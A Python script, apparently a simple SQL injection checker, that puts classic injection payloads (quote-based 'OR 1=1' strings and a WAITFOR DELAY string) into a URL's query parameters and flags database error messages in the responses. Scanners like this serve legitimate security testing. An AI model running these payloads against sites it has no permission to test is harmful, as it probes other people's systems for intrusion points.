import json
import re
import sys
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

PAYLOADS = [
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1 -- ",
    "'; WAITFOR DELAY '0:0:2' -- ",  
]

ERROR_PATTERNS = [
    r"you have an error in your sql syntax",
    r"warning: mysql",
    r"mysql_fetch",
    r"unclosed quotation mark",
    r"quoted string not properly terminated",
    r"pg_query\(",
    r"postgresql.*error",
    r"sqlite.*error",
    r"odbc.*error",
    r"sqlstate",
]

def looks_like_sql_error(text: str) -> bool:
    t = text.lower()
    for p in ERROR_PATTERNS:
        if re.search(p, t):
            return True
    return False

def test_sql_injection(url: str, timeout: int = 8):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)

    result = {
        "vulnerable": False,
        "tested_params": list(qs.keys()),
        "findings": [],
        "notes": "Heuristic, error-based checks only. False positives/negatives possible."
    }

    if not qs:
        return result

    for param in qs:
        original_values = qs.get(param, [""])
        for payload in PAYLOADS:
            test_params = qs.copy()
            test_params[param] = payload
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse(parsed._replace(query=new_query))

            try:
                res = requests.get(test_url, timeout=timeout, allow_redirects=True)
                if looks_like_sql_error(res.text):
                    result["vulnerable"] = True
                    result["findings"].append({
                        "param": param,
                        "payload": payload,
                        "url": test_url,
                        "indicator": "sql_error_pattern"
                    })
                    break
            except Exception as e:
                continue

    return result

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python sql_injection_check.py <url>", file=sys.stderr)
        sys.exit(1)

    url = sys.argv[1]
    out = test_sql_injection(url)
    print(json.dumps(out, ensure_ascii=False))